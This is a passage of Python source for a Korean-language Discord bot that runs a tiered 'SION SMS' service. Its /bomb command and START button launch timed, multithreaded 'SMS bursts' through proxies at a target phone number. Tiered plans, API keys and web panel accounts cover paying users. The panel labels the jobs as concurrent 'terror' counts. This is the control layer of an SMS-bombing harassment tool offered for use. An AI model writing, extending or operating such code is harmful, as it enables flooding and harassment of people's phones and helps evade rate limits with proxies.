            str(self.phone.value),
            self.seconds.value,
            self.threads.value,
        )


async def respond(interaction, *args, **kwargs):
    if interaction.response.is_done():
        await interaction.followup.send(*args, **kwargs)
    else:
        await interaction.response.send_message(*args, **kwargs)


async def dm_ssh_access(interaction, user, password, host, tier, known_host, resent=False, quiet=False):
    web = ssh_web_url()
    if not web:
        await respond(
            interaction,
            "웹 패널 주소가 없습니다. Web Panel workflow를 먼저 실행하세요.",
            ephemeral=True,
        )
        return
    embed = discord.Embed(
        title="SION WEB PANEL",
        color=discord.Color.from_rgb(222, 64, 64),
        description=f"```\n{tier} CONTROL\n```",
    )
    login = f"DISCORD ID: {user}\n"
    if password:
        login += f"PASSWORD: {password}\n"
    else:
        login += "PASSWORD: 디코에서 입력한 비밀번호\n"
    embed.add_field(name="WEB PANEL", value=web, inline=False)
    embed.add_field(name="LOGIN", value=f"```\n{login}\n```", inline=False)
    embed.add_field(
        name="LOGIN NOTE",
        value="웹 패널에서 같은 ID와 비밀번호로 로그인하세요.",
        inline=False,
    )
    embed.add_field(name="CLIENT", value="web browser", inline=False)
    try:
        await interaction.user.send(embed=embed)
    except discord.Forbidden:
        await respond(
            interaction,
            "DM을 보낼 수 없습니다. DM 수신을 켠 뒤 다시 눌러주세요.",
            ephemeral=True,
        )
        return
    if not quiet:
        message = "기존 웹 계정 안내를 DM으로 다시 보냈습니다." if resent else "웹 계정을 만들었습니다. DM을 확인하세요."
        await respond(interaction, message, ephemeral=True)


async def resend_ssh_dm(interaction, account):
    if not ssh_web_url():
        await respond(
            interaction,
            "웹 패널 주소를 찾을 수 없습니다. Web Panel workflow를 먼저 실행하세요.",
            ephemeral=True,
        )
        return
    await dm_ssh_access(
        interaction,
        account["user"],
        None,
        ssh_endpoint(),
        account["tier"],
        "",
        resent=True,
    )


class SshModalOpenView(discord.ui.View):
    def __init__(self, tier):
        super().__init__(timeout=SSH_CAPTCHA_TTL)
        self.tier = tier

    @discord.ui.button(
        label="정보 입력",
        style=discord.ButtonStyle.primary,
        custom_id="sion:tier:web-modal",
    )
    async def open_modal(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.send_modal(SshModal(None, self.tier))


class SshCaptchaView(discord.ui.View):
    def __init__(self, captcha_id):
        super().__init__(timeout=SSH_CAPTCHA_TTL)
        self.captcha_id = captcha_id

    @discord.ui.button(
        label="캡챠 풀기",
        style=discord.ButtonStyle.primary,
        custom_id="sion:tier:ssh-captcha",
    )
    async def solve(self, interaction: discord.Interaction, button: discord.ui.Button):
        record = SSH_CAPTCHAS.get(self.captcha_id)
        if (
            not record
            or record["owner_id"] != interaction.user.id
            or record["expires"] <= time.monotonic()
        ):
            SSH_CAPTCHAS.pop(self.captcha_id, None)
            await interaction.response.send_message(
                "캡챠가 만료됐습니다. WEB 버튼을 다시 누르세요.", ephemeral=True
            )
            return
        await interaction.response.send_modal(SshModal(self.captcha_id, record["tier"]))


class SshModal(discord.ui.Modal, title="SION WEB"):
    def __init__(self, captcha_id=None, tier="ULTRA"):
        super().__init__()
        self.captcha_id = captcha_id
        self.tier = tier
        self.username = discord.ui.TextInput(
            label="DISCORD ID", placeholder="디코에서 쓴 ID", min_length=3, max_length=32
        )
        self.add_item(self.username)
        self.password = discord.ui.TextInput(
            label="PASSWORD",
            style=discord.TextStyle.paragraph,
            min_length=8,
            max_length=64,
        )
        self.add_item(self.password)
        self.answer = None
        if captcha_id:
            self.answer = discord.ui.TextInput(
                label="CAPTCHA", placeholder="보이는 6자리", min_length=6, max_length=6
            )
            self.add_item(self.answer)

    async def on_submit(self, interaction: discord.Interaction):
        tier = ssh_tier(interaction.user)
        if not tier:
            await interaction.response.send_message(
                "MAX / ULTRA / 관리자만 사용할 수 있습니다.", ephemeral=True
            )
            return
        if self.captcha_id:
            record = SSH_CAPTCHAS.get(self.captcha_id)
            if (
                not record
                or record["owner_id"] != interaction.user.id
                or record["expires"] <= time.monotonic()
            ):
                SSH_CAPTCHAS.pop(self.captcha_id, None)
                await interaction.response.send_message(
                    "캡챠가 만료됐습니다. WEB 버튼을 다시 누르세요.", ephemeral=True
                )
                return
            if str(self.answer.value).strip().upper() != record["code"]:
                SSH_CAPTCHAS.pop(self.captcha_id, None)
                await interaction.response.send_message("캡챠가 틀렸습니다.", ephemeral=True)
                return
            SSH_CAPTCHAS.pop(self.captcha_id, None)
        elif tier != "ULTRA":
            await interaction.response.send_message(
                "MAX는 캡챠를 먼저 풀어야 합니다.", ephemeral=True
            )
            return
        user = str(self.username.value).strip().lower()
        if not USER_RE.fullmatch(user):
            await interaction.response.send_message(
                "ID는 영문/숫자/._- 3~32자만 가능합니다.", ephemeral=True
            )
            return
        password = str(self.password.value).strip()
        if len(password) < 8 or any(char.isspace() for char in password):
            await interaction.response.send_message(
                "비밀번호는 공백 없이 8자 이상이어야 합니다.", ephemeral=True
            )
            return
        if not ssh_web_url():
            await interaction.response.send_message(
                "웹 패널 주소를 찾을 수 없습니다. Web Panel workflow를 먼저 실행하세요.",
                ephemeral=True,
            )
            return
        existing = await asyncio.to_thread(find_ssh_account, interaction.user.id)
        if existing:
            await interaction.response.send_message(
                "이미 웹 계정이 있어 기존 접속 정보를 DM으로 보냅니다.", ephemeral=True
            )
            await dm_ssh_access(
                interaction,
                existing["user"],
                None,
                "web",
                existing.get("tier", tier),
                "",
                resent=True,
                quiet=True,
            )
            return
        try:
            create_ssh_account(user, password, interaction.user.id, "web", tier)
        except Exception as exc:
            await interaction.response.send_message(f"계정 생성 실패: {exc}", ephemeral=True)
            return
        await dm_ssh_access(interaction, user, password, "web", tier, "")


class ApiPanelView(discord.ui.View):
    def __init__(self, engine, owner_id):
        super().__init__(timeout=300)
        self.engine = engine
        self.owner_id = owner_id

    def _owner_only(self, interaction):
        return interaction.user.id == self.owner_id

    @discord.ui.button(label="API받기", style=discord.ButtonStyle.primary, custom_id="sion:api:get")
    async def api_get(self, interaction: discord.Interaction, button: discord.ui.Button):
        if not self._owner_only(interaction):
            await interaction.response.send_message("이 패널은 다른 사람이 열었습니다.", ephemeral=True)
            return
        await ensure_key(interaction, self.engine)

    @discord.ui.button(label="API삭제", style=discord.ButtonStyle.danger, custom_id="sion:api:delete")
    async def api_delete(self, interaction: discord.Interaction, button: discord.ui.Button):
        if not self._owner_only(interaction):
            await interaction.response.send_message("이 패널은 다른 사람이 열었습니다.", ephemeral=True)
            return
        await delete_key(interaction, self.engine)

    @discord.ui.button(label="API리셋", style=discord.ButtonStyle.secondary, custom_id="sion:api:reset")
    async def api_reset(self, interaction: discord.Interaction, button: discord.ui.Button):
        if not self._owner_only(interaction):
            await interaction.response.send_message("이 패널은 다른 사람이 열었습니다.", ephemeral=True)
            return
        await rotate_key(interaction, self.engine)


class PanelView(discord.ui.View):
    def __init__(self, engine):
        super().__init__(timeout=None)
        self.engine = engine

    @discord.ui.button(label="START", style=discord.ButtonStyle.danger, custom_id="sion:tier:bomb")
    async def start(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.send_modal(BombModal(self.engine, interaction.user))

    @discord.ui.button(label="STOP", style=discord.ButtonStyle.danger, custom_id="sion:tier:stop")
    async def stop(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.send_modal(StopModal(self.engine))

    @discord.ui.button(label="STATUS", style=discord.ButtonStyle.secondary, custom_id="sion:tier:status")
    async def status(self, interaction: discord.Interaction, button: discord.ui.Button):
        await interaction.response.send_message(
            status_message(interaction, self.engine), ephemeral=True
        )

    @discord.ui.button(label="API", style=discord.ButtonStyle.secondary, custom_id="sion:tier:api")
    async def api(self, interaction: discord.Interaction, button: discord.ui.Button):
        if not can_use_api(interaction.user):
            await interaction.response.send_message("ULTRA 또는 관리자만 사용할 수 있습니다.", ephemeral=True)
            return
        await interaction.response.send_message(
            embed=api_embed(self.engine),
            view=ApiPanelView(self.engine, interaction.user.id),
            ephemeral=True,
        )

    @discord.ui.button(label="WEB", style=discord.ButtonStyle.secondary, custom_id="sion:tier:web")
    async def ssh(self, interaction: discord.Interaction, button: discord.ui.Button):
        await respond(interaction, "WEB 처리 중...", ephemeral=True)
        try:
            existing = await asyncio.to_thread(find_ssh_account, interaction.user.id)
        except Exception as exc:
            await respond(interaction, f"계정 조회 실패: {exc}", ephemeral=True)
            return
        if existing:
            await resend_ssh_dm(interaction, existing)
            return
        tier = ssh_tier(interaction.user)
        if not tier:
            await respond(interaction, "MAX / ULTRA / 관리자만 사용할 수 있습니다.", ephemeral=True)
            return
        if tier == "ULTRA":
            await respond(
                interaction,
                "WEB 계정 정보를 입력하세요.",
                view=SshModalOpenView(tier),
                ephemeral=True,
            )
            return
        captcha_id, art = new_ssh_captcha(interaction.user.id, tier)
        await respond(
            interaction,
            "MAX 캡챠 — 아래 글자를 180초 안에 입력하세요.\n"
            f"```\n{art}\n```",
            view=SshCaptchaView(captcha_id),
            ephemeral=True,
        )


def panel_embed(engine):
    embed = discord.Embed(
        title="SION SMS",
        description=f"```\n활성작업: {engine.active_count}\n프록시: {len(PROXIES)}\n```",
        color=discord.Color.from_rgb(155, 20, 35),
    )
    embed.add_field(
        name="사용법",
        value="```\nSTART -> 발송\nSTATUS -> 핑 / 작업 수\nSTOP -> 정지\nAPI -> 키 관리\nWEB -> MAX/ULTRA 접속\n```",
        inline=True,
    )
    limits = "\n".join(
        f"{name:<5} {int(CONFIG['roles'][name].get('concurrent', 1))}"
        for name in TIER_ORDER
    )
    embed.add_field(name="동시테러수", value=f"```\n{limits}\n```", inline=True)
    return embed


def api_embed(engine):
    key = engine.api_key()
    state = "등록됨" if key and not key.startswith("FILL") else "없음"
    embed = discord.Embed(
        title="SION API MANAGER",
        description=(
            "```\n"
            "ULTRA / ADMIN ONLY\n"
            f"현재 키 상태: {state}\n"
            "키는 버튼을 누른 사람에게만 DM으로 전달됩니다.\n"
            "```"
        ),
        color=discord.Color.from_rgb(155, 20, 35),
    )
    embed.add_field(
        name="API받기",
        value="```\n키가 없으면 새로 만들고, 있으면 기존 키를 보여줍니다.\nPython / Node.js 예제가 함께 전달됩니다.\n```",
        inline=False,
    )
    embed.add_field(
        name="API삭제",
        value="```\n저장된 키를 삭제하고 저장소의 키 파일을 비웁니다.\n```",
        inline=False,
    )
    embed.add_field(
        name="API리셋",
        value="```\n새 키로 교체합니다. 기존 키는 바로 사용할 수 없습니다.\n```",
        inline=False,
    )
    return embed


def attach_commands(bot, engine):
    tree = bot.tree

    @tree.command(name="panel", description="open the control panel")
    @app_commands.guild_only()
    async def panel_cmd(interaction: discord.Interaction):
        if not is_admin(interaction.user):
            await interaction.response.send_message("관리자만 사용할 수 있습니다.", ephemeral=True)
            return
        await interaction.response.defer()
        message = await interaction.followup.send(embed=panel_embed(engine), view=PanelView(engine))
        ref = [message.channel.id, message.id]
        if ref not in engine.panel_refs:
            engine.panel_refs.append(ref)
            await asyncio.to_thread(persist_panel_refs, engine.panel_refs)

    @tree.command(name="bomb", description="start an SMS burst")
    @app_commands.guild_only()
    @app_commands.describe(
        phone="01012345678",
        seconds="plan-capped seconds",
        threads="plan-capped workers",
        proxies="proxy count; 0 = all",
    )
    async def bomb_cmd(interaction: discord.Interaction, phone: str, seconds: int = 30,
                       threads: int = 32, proxies: int = 0):
        await interaction.response.defer(ephemeral=True)
        job, error = engine.start_job(interaction.user, phone, seconds, threads, "", proxies)
        if error:
            await interaction.followup.send(f"요청이 반려되었습니다: {error}", ephemeral=True)
            return
        message = await interaction.followup.send(
            embed=job_embed(job, "전송 시작"), ephemeral=True, wait=True
        )
        asyncio.create_task(engine.watch_job(job, message))

    @tree.command(name="status", description="show ping and active work")
    @app_commands.guild_only()
    async def status_cmd(interaction: discord.Interaction):
        await interaction.response.send_message(
            status_message(interaction, engine), ephemeral=True
        )

    @tree.command(name="stop", description="stop one job by id, or all jobs")
    @app_commands.guild_only()
    @app_commands.describe(job_id="비우면 전체 정지")
    async def stop_cmd(interaction: discord.Interaction, job_id: str = ""):
        raw = job_id.strip().lower()
        if raw:
            ok = engine.stop_job(raw, interaction.user.id)
            message = f"작업 `{raw}`을 정지했습니다." if ok else "해당 작업을 찾을 수 없습니다."
        else:
            count = engine.stop_owner(interaction.user.id)
            message = f"{count}개 작업을 정지했습니다." if count else "진행 중인 작업이 없습니다."
        await interaction.response.send_message(message, ephemeral=True)
        await engine.refresh_presence()

    @tree.command(name="api", description="open the ULTRA API manager")
    @app_commands.guild_only()
    async def api_cmd(interaction: discord.Interaction):
        if not can_use_api(interaction.user):
            await interaction.response.send_message("ULTRA 또는 관리자만 사용할 수 있습니다.", ephemeral=True)
            return
        await interaction.response.send_message(
            embed=api_embed(engine),
            view=ApiPanelView(engine, interaction.user.id),
            ephemeral=True,
        )

    @tree.command(name="apikey", description="rotate the single ULTRA API key")
    @app_commands.guild_only()
    async def apikey_cmd(interaction: discord.Interaction):
        await rotate_key(interaction, engine)

    @tree.command(name="apidel", description="delete the ULTRA API key")
    @app_commands.guild_only()
    async def apidel_cmd(interaction: discord.Interaction):
        await delete_key(interaction, engine)

    @tree.command(name="apirequest", description="dispatch an API request from Discord")
    @app_commands.guild_only()
    @app_commands.describe(
        phone="01012345678",
        seconds="plan-capped seconds",
        threads="plan-capped workers",
    )
    async def apirequest_cmd(interaction: discord.Interaction, phone: str, seconds: int = 30,
                             threads: int = 32):
        await send_api_request(interaction, engine, phone, seconds, threads)


async def main():
    token = os.environ.get("DISCORD_TOKEN") or CONFIG.get("discord_token", "")
    if not token or token.startswith("FILL"):
        raise SystemExit("DISCORD_TOKEN 설정이 필요합니다.")

    intents = discord.Intents.default()
    bot = commands.Bot(command_prefix="!", intents=intents)
    engine = Engine(CONFIG)
    engine.presence = bot
    attach_commands(bot, engine)
    booted = False
    presence_task = None

    async def presence_loop():
        while True:
            await asyncio.sleep(3)
            await engine.refresh_presence()

    async def refresh_panels():
        stale = []
        for ref in list(engine.panel_refs):
            try:
                channel = await bot.fetch_channel(ref[0])
                message = await channel.fetch_message(ref[1])
                await message.edit(embed=panel_embed(engine), view=PanelView(engine))
            except (discord.NotFound, discord.Forbidden, discord.HTTPException):
                stale.append(ref)
        for ref in stale:
            if ref in engine.panel_refs:
                engine.panel_refs.remove(ref)
        if stale:
            await asyncio.to_thread(persist_panel_refs, engine.panel_refs)

    engine.refresh_panels = refresh_panels

    @bot.event
    async def setup_hook():
        bot.add_view(PanelView(engine))
        await bot.tree.sync()

    @bot.event
    async def on_ready():
        nonlocal booted, presence_task
        if not booted:
            booted = True
            guild_id = int(CONFIG.get("guild_id") or 0)
            guild = bot.get_guild(guild_id) if guild_id else (bot.guilds[0] if bot.guilds else None)
            if guild is None:
                print("사용 가능한 길드가 없습니다.", flush=True)
            else:
                CONFIG["guild_id"] = guild.id
                await engine.sync_roles(guild)
                save_config()
        print(f"online as {bot.user} | guild {CONFIG.get('guild_id', 0)}", flush=True)
        await engine.refresh_presence()
        if presence_task is None:
            presence_task = asyncio.create_task(presence_loop())

    await bot.start(token)


if __name__ == "__main__":
    asyncio.run(main())
